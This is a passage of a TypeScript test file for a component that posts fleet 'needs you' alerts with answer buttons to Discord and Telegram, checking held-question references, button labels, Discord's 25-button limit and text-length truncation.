    await discord.notifyAlert("g", { type: "hang", instanceName: "", message, choices });
    expect(send.mock.calls.at(-1)![0]).not.toHaveProperty("allowedMentions");
  });

  it.each(["discord", "telegram"] as const)("%s: two held questions for one agent: line, buttons and card name the same one, and it alone is acted on", async platform => {
    const r = rig(platform), items = [hold(), hold({ id: "hold:q2", since: Date.parse("2026-12-26T03:50:00Z") })], h = withHold(r, items);
    r.fm.fleetConfig.instances.agent.display_name = "A very long display name for one agent, well over forty characters";
    await r.start();
    const refs = items.map(i => hubHoldRef({ id: `hub:${i.id}` })), list = r.list()!;
    expect(new Set(refs).size).toBe(2);
    for (const ref of refs) {
      expect(ref).toMatch(/^[0-9A-F]{6}$/);
      expect(list[1].text.split("\n").filter(l => l.includes(ref))).toHaveLength(1);
      expect(list[1].choices.filter(c => c.label.endsWith(` · ${ref}`)).map(c => c.label.split(" · ")[0])).toEqual(["Try again", "Close question"]);
    }
    expect(new Set(list[1].choices.map(c => c.label)).size).toBe(4);
    expect(list[1].text).not.toMatch(/q1|q2/);   // the Hub's own id stays out of the chat
    const label = (verb: string, ref: string) => list[1].choices.find(c => c.label.startsWith(verb) && c.label.endsWith(ref))!.label;
    await r.press(list, label("Try again", refs[1]!));
    expect(h.retry.mock.calls).toEqual([["hold:q2"]]);
    await r.press(r.list(), label("Close question", refs[0]!)); const first = r.card()!;
    await r.press(r.list(), label("Close question", refs[1]!)); const second = r.card()!;
    expect(first[0]).not.toBe(second[0]);
    expect([first, second].map(c => c[1].text.split("\n")[0]!.includes(refs[0]!))).toEqual([true, false]);
    expect([first, second].map(c => c[1].text.split("\n")[0]!.includes(refs[1]!))).toEqual([false, true]);
    await r.press(second, "Close question");
    expect(h.close.mock.calls.map(c => c[0])).toEqual(["hold:q2"]);
    expect(r.messages.get(first[0])!.choices).toHaveLength(2);   // the other one still waits for its own answer
  });

  it("a held question keeps its reference when another one goes", async () => {
    const r = rig(), h = withHold(r, [hold(), hold({ id: "hold:q2" })]);
    await r.start();
    const ref = hubHoldRef({ id: "hub:hold:q2" });
    expect(r.list()![1].text).toContain(ref);
    h.held.items = [hold({ id: "hold:q2" })];
    r.fm.needsYou.recompute(); await r.settle(10_000);
    expect(r.list()![1].choices.map(c => c.label.endsWith(ref))).toEqual([true, true]);
  });

  it("only buttons that are really made count towards Discord's 25: a fleet-wide blocked card has none", () => {
    const blocked = Array.from({ length: 25 }, (_, i): NeedsYouItem => ({ id: `task:${i}`, type: "task", instance: "", fleetWide: true, reason: "task_blocked", detail: "", since: 1, card: { code: `M-${i}`, version: 1 } }));
    const answered = (n: number) => Array.from({ length: n }, (_, i): NeedsYouItem => ({ id: `d${i}`, type: "delivery", instance: `t${i}`, reason: "delivery_failed", detail: "", since: 1, deliveryId: `d${i}` }));
    const shown = (items: NeedsYouItem[]) => { const { text, ackable } = renderLiveMessage(items.map(item => ({ item, title: "T" })), 100_000, words); return { lines: text.split("\n").filter(l => l.startsWith("•")).length, ackable: ackable.length }; };
    expect(shown([...blocked, ...answered(25)])).toEqual({ lines: 50, ackable: 25 });
    expect(shown([...blocked, ...answered(26)])).toEqual({ lines: 50, ackable: 25 });
    // The same card in its own world shows its question on the web, and takes an answer here.
    expect(chatVerbs({ ...blocked[0]!, fleetWide: undefined })).toEqual(["answer"]);
  });

  it("every line it shows that can be answered here has its buttons", () => {
    const deliveries = Array.from({ length: 12 }, (_, i) => ({ deliveryId: `d${i}`, state: "failed" as const, source: "s", target: `t${i}`, kind: "k", finishedAt: i * 1000 }));
    const { text, ackable } = renderLiveMessage(deriveNeedsYou({ ...base, deliveries }).map(item => ({ item, title: "T" })), 100_000, words);
    expect(text.split("\n")).toHaveLength(1 + 12);
    expect(ackable).toHaveLength(12);
  });

  it("stays within the platform's text and 25 buttons; what doesn't fit is counted and points to the web", () => {
    const tasks = Array.from({ length: 30 }, (_, i) => ({ uuid: `u${i}`, code: `M-${i}`, version: 1, title: "Review", status: "review" as const, assignee: `agent-${i}`, since: i }));
    const lines = deriveNeedsYou({ ...base, tasks } as never).map(item => ({ item, title: "T".repeat(40) }));
    const roomy = renderLiveMessage(lines, 100_000, words, undefined, 4_000);
    expect(roomy.ackable).toHaveLength(12);                                     // two buttons each, 25 at most
    expect(roomy.text).toContain("needs.live_more(18)");
    const long = renderLiveMessage(lines.map(l => ({ ...l, title: "T".repeat(300) })), 100_000, words, undefined, 1_900);
    expect(long.text.length).toBeLessThanOrEqual(1_900);
    expect(long.text).toMatch(/needs\.live_more\(\d+\)$/);
    expect(long.ackable).toHaveLength(long.text.split("\n").length - 2);
  });
});
